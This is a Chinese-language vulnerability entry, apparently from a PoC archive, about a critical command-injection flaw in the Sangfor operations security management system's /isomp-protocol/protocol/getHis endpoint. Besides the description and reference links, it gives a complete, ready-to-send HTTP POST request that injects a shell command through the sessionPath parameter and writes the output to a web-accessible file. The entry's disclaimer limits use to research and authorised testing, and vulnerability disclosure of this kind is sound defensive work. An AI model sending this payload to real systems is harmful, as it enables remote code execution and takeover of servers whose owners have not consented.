---
title: 深信服运维安全管理系统 /isomp-protocol/protocol/getHis 代码执行漏洞
cve: ''
severity: 严重
type: 代码执行
vendor: 深信服
product: 深信服运维安全管理系统
published: '2026-02-06'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/5MMRB4zueF7ddCeao7bSkS_o_lT84bmIT60ZBM7n_g0CicSu00Dy9U8Fh1GW_WIEe-bKY3kssd9mlZpy-DnqK8UnivlAKu9X4vhMYdtN8J6LLYHD82DQ-r-Q6uCM83nCia_KJqaTQG2kDg
references:
- https://github.com/master-abc/cve/issues/11
- https://www.sangfor.com.cn/sec_center/details/5802e177c6a84e1eb7389809936a13fc
- https://www.sentinelone.com/vulnerability-database/cve-2025-15500/
- https://cve.imfht.com/detail/CVE-2025-15500?lang=en
- https://github.com/advisories/GHSA-crr3-w29j-c6x6
- https://radar.offseq.com/threat/cve-2025-15500-os-command-injection-in-sangfor-ope-5c54cb5a
- https://vuldb.com/vuln/340345
- https://cve.imfht.com/intel/535715?lang=en
- https://cve.imfht.com/intel/535724
---

# 深信服运维安全管理系统 /isomp-protocol/protocol/getHis 代码执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/5MMRB4zueF7ddCeao7bSkS_o_lT84bmIT60ZBM7n_g0CicSu00Dy9U8Fh1GW_WIEe-bKY3kssd9mlZpy-DnqK8UnivlAKu9X4vhMYdtN8J6LLYHD82DQ-r-Q6uCM83nCia_KJqaTQG2kDg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：代码执行
- **影响产品**：深信服运维安全管理系统
- **收录日期**：2026-02-06
- **PoC 状态**：Public

## 描述

深信服运维安全管理系统 /isomp-protocol/protocol/getHis 接口存在远程代码执行漏洞，攻击者可通过构造恶意的 POST 请求，在 sessionPath 参数中注入系统命令，命令执行结果会被写入到 /usr/local/tomcat/webapps/isomp-protocol/okm.txt 文件中，攻击者可通过访问该文件获取命令执行结果，进而控制整个服务器。

## PoC

```http
POST /isomp-protocol/protocol/getHis HTTP/1.1
Host: 
Content-Type: application/x-www-form-urlencoded; charset=UTF-8
Content-Length: 75
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.3 Mobile/15E148 Safari/604.1
Accept-Encoding: gzip
Connection: keep-alive,close

sessionPath=;id>/usr/local/tomcat/webapps/isomp-protocol/ok3sr2m.txt;&sid=1
```

独立文件：[`pocs/2026/2026_深信服运维安全管理系统-isomp-protocol-protocol-gethis-代码执行漏洞.http`](../../pocs/2026/2026_深信服运维安全管理系统-isomp-protocol-protocol-gethis-代码执行漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://github.com/master-abc/cve/issues/11
- https://www.sangfor.com.cn/sec_center/details/5802e177c6a84e1eb7389809936a13fc
- https://www.sentinelone.com/vulnerability-database/cve-2025-15500/
- https://cve.imfht.com/detail/CVE-2025-15500?lang=en
- https://github.com/advisories/GHSA-crr3-w29j-c6x6
- https://radar.offseq.com/threat/cve-2025-15500-os-command-injection-in-sangfor-ope-5c54cb5a
- https://vuldb.com/vuln/340345
- https://cve.imfht.com/intel/535715?lang=en
- https://cve.imfht.com/intel/535724
